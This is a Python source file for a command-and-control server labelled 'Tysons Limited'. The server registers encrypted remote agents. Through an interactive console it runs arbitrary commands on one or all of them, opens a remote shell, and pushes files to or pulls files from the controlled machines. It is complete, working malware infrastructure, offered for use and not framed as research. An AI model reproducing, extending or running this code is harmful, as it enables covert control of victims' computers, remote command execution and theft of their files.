#!/usr/bin/env python3
"""
Tysons Limited - Remote Command & Control Server
Version: 2.0.0
"""

import socket
import threading
import json
import base64
import hashlib
import time
import os
import sys
import subprocess
from datetime import datetime
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

class C2Server:
    def __init__(self, host='t3ymnco6c.localto.net', port=7818):
        self.host = host
        self.port = port
        self.agents = {}  # agent_id -> {'socket': socket, 'ip': ip, 'connected': timestamp}
        self.commands = {}  # agent_id -> [commands]
        self.results = {}  # agent_id -> [results]
        self.lock = threading.Lock()
        
        # Encryption
        self.encryption_key = self.generate_key()
        self.cipher_suite = Fernet(self.encryption_key)
        
        # Database (for persistence)
        self.db_file = "c2_database.json"
        self.load_database()
        
    def generate_key(self):
        """Generate encryption key"""
        password = b"TysonsC2System2024"
        salt = b"TysonsSalt"
        kdf = PBKDF2HMAC(
            algorithm=hashes.SHA256(),
            length=32,
            salt=salt,
            iterations=100000,
        )
        key = base64.urlsafe_b64encode(kdf.derive(password))
        return key
    
    def encrypt(self, data):
        """Encrypt data"""
        return self.cipher_suite.encrypt(json.dumps(data).encode())
    
    def decrypt(self, data):
        """Decrypt data"""
        try:
            decrypted = self.cipher_suite.decrypt(data)
            return json.loads(decrypted.decode())
        except:
            return None
    
    def load_database(self):
        """Load database from file"""
        try:
            with open(self.db_file, 'r') as f:
                data = json.load(f)
                self.agents = data.get('agents', {})
                self.commands = data.get('commands', {})
                self.results = data.get('results', {})
        except:
            self.agents = {}
            self.commands = {}
            self.results = {}
    
    def save_database(self):
        """Save database to file"""
        with self.lock:
            data = {
                'agents': self.agents,
                'commands': self.commands,
                'results': self.results,
                'timestamp': datetime.now().isoformat()
            }
            with open(self.db_file, 'w') as f:
                json.dump(data, f, indent=2)
    
    def handle_agent(self, conn, addr):
        """Handle agent connection"""
        agent_id = None
        
        try:
            # Get agent identification
            data = conn.recv(4096)
            if not data:
                return
            
            try:
                decrypted = self.decrypt(data)
                if decrypted and decrypted.get('type') == 'register':
                    agent_id = decrypted.get('agent_id')
                    hostname = decrypted.get('hostname', 'Unknown')
                    platform = decrypted.get('platform', 'Unknown')
                    
                    with self.lock:
                        if agent_id not in self.agents:
                            self.agents[agent_id] = {
                                'id': agent_id,
                                'hostname': hostname,
                                'platform': platform,
                                'ip': addr[0],
                                'port': addr[1],
                                'connected': datetime.now().isoformat(),
                                'last_seen': datetime.now().isoformat(),
                                'socket': conn,
                                'status': 'active'
                            }
                            self.commands[agent_id] = []
                            self.results[agent_id] = []
                            print(f"[+] New agent registered: {agent_id} from {addr[0]}:{addr[1]}")
                        else:
                            self.agents[agent_id]['last_seen'] = datetime.now().isoformat()
                            self.agents[agent_id]['socket'] = conn
                            self.agents[agent_id]['status'] = 'active'
                            print(f"[*] Agent {agent_id} reconnected")
                    
                    # Send acknowledgment
                    conn.send(self.encrypt({'type': 'registered', 'status': 'ok'}))
                    
            except Exception as e:
                print(f"[-] Error during registration: {e}")
                return
            
            # Main agent communication loop
            while True:
                try:
                    data = conn.recv(4096)
                    if not data:
                        break
                    
                    decrypted = self.decrypt(data)
                    if decrypted:
                        msg_type = decrypted.get('type')
                        
                        if msg_type == 'result':
                            # Command result
                            command_id = decrypted.get('command_id')
                            output = decrypted.get('output', '')
                            status = decrypted.get('status', 'error')
                            
                            with self.lock:
                                self.results[agent_id].append({
                                    'command_id': command_id,
                                    'output': output,
                                    'status': status,
                                    'timestamp': datetime.now().isoformat()
                                })
                            
                            print(f"[+] Command {command_id} completed on {agent_id}: {status}")
                            
                        elif msg_type == 'heartbeat':
                            # Update last seen
                            with self.lock:
                                self.agents[agent_id]['last_seen'] = datetime.now().isoformat()
                            conn.send(self.encrypt({'type': 'heartbeat_ack', 'status': 'ok'}))
                            
                        elif msg_type == 'file_upload':
                            # File upload response
                            filename = decrypted.get('filename')
                            size = decrypted.get('size')
                            print(f"[+] File uploaded from {agent_id}: {filename} ({size} bytes)")
                            
                        elif msg_type == 'error':
                            print(f"[-] Agent {agent_id} error: {decrypted.get('message')}")
                    
                    # Send pending commands
                    self.send_pending_commands(agent_id, conn)
                    
                except Exception as e:
                    print(f"[-] Error in agent loop: {e}")
                    break
            
        except Exception as e:
            print(f"[-] Agent handler error: {e}")
        
        finally:
            # Clean up
            with self.lock:
                if agent_id and agent_id in self.agents:
                    self.agents[agent_id]['status'] = 'disconnected'
                    print(f"[*] Agent {agent_id} disconnected")
            conn.close()
            self.save_database()
    
    def send_pending_commands(self, agent_id, conn):
        """Send pending commands to agent"""
        with self.lock:
            if agent_id in self.commands and self.commands[agent_id]:
                for cmd in self.commands[agent_id]:
                    if cmd.get('status') == 'pending':
                        cmd['status'] = 'sent'
                        cmd['sent_time'] = datetime.now().isoformat()
                        try:
                            conn.send(self.encrypt({
                                'type': 'command',
                                'command_id': cmd['id'],
                                'command': cmd['command'],
                                'args': cmd.get('args', [])
                            }))
                            print(f"[*] Command {cmd['id']} sent to {agent_id}")
                        except:
                            cmd['status'] = 'pending'
                            break
                self.save_database()
    
    def send_command(self, agent_id, command, args=[]):
        """Send command to specific agent"""
        with self.lock:
            if agent_id not in self.agents:
                return False, "Agent not found"
            
            if self.agents[agent_id]['status'] != 'active':
                return False, "Agent not active"
            
            command_id = hashlib.md5(f"{agent_id}{command}{time.time()}".encode()).hexdigest()[:8]
            
            if agent_id not in self.commands:
                self.commands[agent_id] = []
            
            self.commands[agent_id].append({
                'id': command_id,
                'command': command,
                'args': args,
                'status': 'pending',
                'created_time': datetime.now().isoformat()
            })
            
            # Try to send immediately
            conn = self.agents[agent_id].get('socket')
            if conn:
                try:
                    conn.send(self.encrypt({
                        'type': 'command',
                        'command_id': command_id,
                        'command': command,
                        'args': args
                    }))
                    self.commands[agent_id][-1]['status'] = 'sent'
                    self.commands[agent_id][-1]['sent_time'] = datetime.now().isoformat()
                except:
                    pass
            
            self.save_database()
            return True, command_id
    
    def get_results(self, agent_id=None):
        """Get command results"""
        with self.lock:
            if agent_id:
                if agent_id in self.results:
                    results = self.results[agent_id]
                    self.results[agent_id] = []
                    return results
                return []
            else:
                # Get all results
                all_results = {}
                for aid, results in self.results.items():
                    all_results[aid] = results
                    self.results[aid] = []
                return all_results
    
    def list_agents(self):
        """List all agents"""
        with self.lock:
            return {aid: {k: v for k, v in info.items() if k != 'socket'} 
                    for aid, info in self.agents.items()}
    
    def broadcast_command(self, command, args=[]):
        """Send command to all active agents"""
        results = {}
        with self.lock:
            for agent_id in self.agents:
                if self.agents[agent_id]['status'] == 'active':
                    success, cmd_id = self.send_command(agent_id, command, args)
                    results[agent_id] = {'success': success, 'command_id': cmd_id if success else None}
        return results
    
    def start(self):
        """Start C2 server"""
        print("="*70)
        print("🎯 Tysons Limited - Remote C2 Server")
        print("="*70)
        print(f"Listening on: {self.host}:{self.port}")
        print(f"Encryption Key: {base64.b64encode(self.encryption_key).decode()[:16]}...")
        print("="*70)
        print("[+] Server started. Waiting for agents...")
        print("[+] Press Ctrl+C to stop")
        
        server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server_socket.bind((self.host, self.port))
        server_socket.listen(50)
        
        try:
            while True:
                conn, addr = server_socket.accept()
                print(f"[*] Incoming connection from {addr[0]}:{addr[1]}")
                
                # Start agent handler thread
                thread = threading.Thread(target=self.handle_agent, args=(conn, addr))
                thread.daemon = True
                thread.start()
                
        except KeyboardInterrupt:
            print("\n[!] Server shutting down...")
            server_socket.close()
            self.save_database()
            print("[+] Database saved")
            sys.exit(0)

# ========================================================================
# C2 COMMAND INTERFACE
# ========================================================================

class C2CommandInterface:
    """Interactive command interface for C2 server"""
    
    def __init__(self, server):
        self.server = server
        self.running = True
        self.current_agent = None
    
    def run(self):
        """Run interactive command interface"""
        print("\n" + "="*70)
        print("🎯 C2 Command Interface")
        print("="*70)
        print("Commands:")
        print("  agents          - List all agents")
        print("  select <id>     - Select agent")
        print("  exec <cmd>      - Execute command on selected agent")
        print("  broadcast <cmd> - Execute command on all agents")
        print("  results         - Show command results")
        print("  shell           - Start interactive shell on selected agent")
        print("  upload <file>   - Upload file to selected agent")
        print("  download <file> - Download file from selected agent")
        print("  help            - Show this help")
        print("  exit            - Exit interface")
        print("="*70)
        
        while self.running:
            try:
                # Show prompt
                if self.current_agent:
                    prompt = f"({self.current_agent})> "
                else:
                    prompt = "(C2)> "
                
                cmd = input(prompt).strip()
                if not cmd:
                    continue
                
                parts = cmd.split()
                command = parts[0].lower()
                args = parts[1:] if len(parts) > 1 else []
                
                if command == 'exit':
                    self.running = False
                elif command == 'help':
                    self.show_help()
                elif command == 'agents':
                    self.list_agents()
                elif command == 'select':
                    if args:
                        self.select_agent(args[0])
                    else:
                        print("Usage: select <agent_id>")
                elif command == 'exec':
                    if args and self.current_agent:
                        self.execute_command(' '.join(args))
                    elif not self.current_agent:
                        print("No agent selected. Use 'select' first.")
                    else:
                        print("Usage: exec <command>")
                elif command == 'broadcast':
                    if args:
                        self.broadcast_command(' '.join(args))
                    else:
                        print("Usage: broadcast <command>")
                elif command == 'results':
                    self.show_results()
                elif command == 'shell':
                    if self.current_agent:
                        self.interactive_shell()
                    else:
                        print("No agent selected. Use 'select' first.")
                elif command == 'upload':
                    if args:
                        self.upload_file(args[0])
                    else:
                        print("Usage: upload <file_path>")
                elif command == 'download':
                    if args:
                        self.download_file(args[0])
                    else:
                        print("Usage: download <file_path>")
                else:
                    print(f"Unknown command: {command}")
                    
            except KeyboardInterrupt:
                print("\n[!] Exiting...")
                break
            except Exception as e:
                print(f"[-] Error: {e}")
    
    def show_help(self):
        """Show help"""
        print("\nCommands:")
        print("  agents          - List all agents")
        print("  select <id>     - Select agent")
        print("  exec <cmd>      - Execute command on selected agent")
        print("  broadcast <cmd> - Execute command on all agents")
        print("  results         - Show command results")
        print("  shell           - Start interactive shell on selected agent")
        print("  upload <file>   - Upload file to selected agent")
        print("  download <file> - Download file from selected agent")
        print("  help            - Show this help")
        print("  exit            - Exit interface\n")
    
    def list_agents(self):
        """List all agents"""
        agents = self.server.list_agents()
        if not agents:
            print("No agents registered")
            return
        
        print("\n=== Agents ===")
        for aid, info in agents.items():
            status = info.get('status', 'unknown')
            hostname = info.get('hostname', 'Unknown')
            ip = info.get('ip', 'Unknown')
            last_seen = info.get('last_seen', 'Never')
            print(f"  {aid}: {hostname} ({ip}) - {status} - Last seen: {last_seen}")
        print()
    
    def select_agent(self, agent_id):
        """Select an agent"""
        agents = self.server.list_agents()
        if agent_id not in agents:
            print(f"Agent {agent_id} not found")
            return
        
        self.current_agent = agent_id
        print(f"Selected agent: {agent_id}")
    
    def execute_command(self, command):
        """Execute command on selected agent"""
        if not self.current_agent:
            print("No agent selected")
            return
        
        success, cmd_id = self.server.send_command(self.current_agent, command)
        if success:
            print(f"Command sent (ID: {cmd_id})")
        else:
            print(f"Failed to send command: {cmd_id}")
    
    def broadcast_command(self, command):
        """Broadcast command to all agents"""
        results = self.server.broadcast_command(command)
        print(f"Broadcast sent to {len(results)} agents")
        for aid, result in results.items():
            status = "✓" if result['success'] else "✗"
            print(f"  {aid}: {status} (ID: {result['command_id']})")
    
    def show_results(self):
        """Show command results"""
        results = self.server.get_results()
        if not results:
            print("No results available")
            return
        
        print("\n=== Command Results ===")
        for aid, aid_results in results.items():
            print(f"\nAgent: {aid}")
            for result in aid_results:
                cmd_id = result.get('command_id')
                output = result.get('output', '')
                status = result.get('status', 'unknown')
                timestamp = result.get('timestamp', '')
                print(f"  [{cmd_id}] {status} ({timestamp})")
                if output:
                    print(f"    Output: {output[:200]}{'...' if len(output) > 200 else ''}")
    
    def interactive_shell(self):
        """Start interactive shell on selected agent"""
        if not self.current_agent:
            print("No agent selected")
            return
        
        print(f"Starting interactive shell on {self.current_agent}")
        print("Type 'exit' to return to C2 interface")
        print("="*50)
        
        while True:
            try:
                cmd = input(f"{self.current_agent}$ ").strip()
                if cmd.lower() == 'exit':
                    break
                if not cmd:
                    continue
                
                success, cmd_id = self.server.send_command(self.current_agent, cmd)
                if not success:
                    print(f"Failed to send command")
                    continue
                
                # Wait for result
                for _ in range(50):  # 10 second timeout
                    time.sleep(0.2)
                    results = self.server.get_results(self.current_agent)
                    if results:
                        for result in results:
                            if result.get('command_id') == cmd_id:
                                output = result.get('output', '')
                                if output:
                                    print(output)
                                break
                    if results:
                        break
                
            except KeyboardInterrupt:
                print("\n[!] Exiting shell...")
                break
    
    def upload_file(self, file_path):
        """Upload file to selected agent"""
        if not self.current_agent:
            print("No agent selected")
            return
        
        if not os.path.exists(file_path):
            print(f"File not found: {file_path}")
            return
        
        with open(file_path, 'rb') as f:
            content = f.read()
        
        filename = os.path.basename(file_path)
        encoded = base64.b64encode(content).decode()
        
        success, cmd_id = self.server.send_command(
            self.current_agent,
            'upload',
            [filename, encoded]
        )
        
        if success:
            print(f"Upload command sent (ID: {cmd_id})")
        else:
            print(f"Failed to send upload command")
    
    def download_file(self, file_path):
        """Download file from selected agent"""
        if not self.current_agent:
            print("No agent selected")
            return
        
        success, cmd_id = self.server.send_command(
            self.current_agent,
            'download',
            [file_path]
        )
        
        if success:
            print(f"Download command sent (ID: {cmd_id})")
            print("Waiting for result...")
            
            # Wait for result
            for _ in range(50):
                time.sleep(0.2)
                results = self.server.get_results(self.current_agent)
                if results:
                    for result in results:
                        if result.get('command_id') == cmd_id:
                            output = result.get('output', '')
                            if output:
                                try:
                                    data = base64.b64decode(output)
                                    local_filename = os.path.basename(file_path)
                                    with open(local_filename, 'wb') as f:
                                        f.write(data)
                                    print(f"File downloaded: {local_filename} ({len(data)} bytes)")
                                except:
                                    print("Failed to decode file data")
                            break
                    if results:
                        break
        else:
            print(f"Failed to send download command")

# ========================================================================
# MAIN
# ========================================================================

if __name__ == "__main__":
    import sys
    
    # Parse arguments
    host = '0.0.0.0'
    port = 4444
    
    if len(sys.argv) > 1:
        host = sys.argv[1]
    if len(sys.argv) > 2:
        port = int(sys.argv[2])
    
    # Start server
    server = C2Server(host, port)
    
    # Start server thread
    server_thread = threading.Thread(target=server.start)
    server_thread.daemon = True
    server_thread.start()
    
    # Give server time to start
    time.sleep(2)
    
    # Start command interface
    interface = C2CommandInterface(server)
    interface.run()
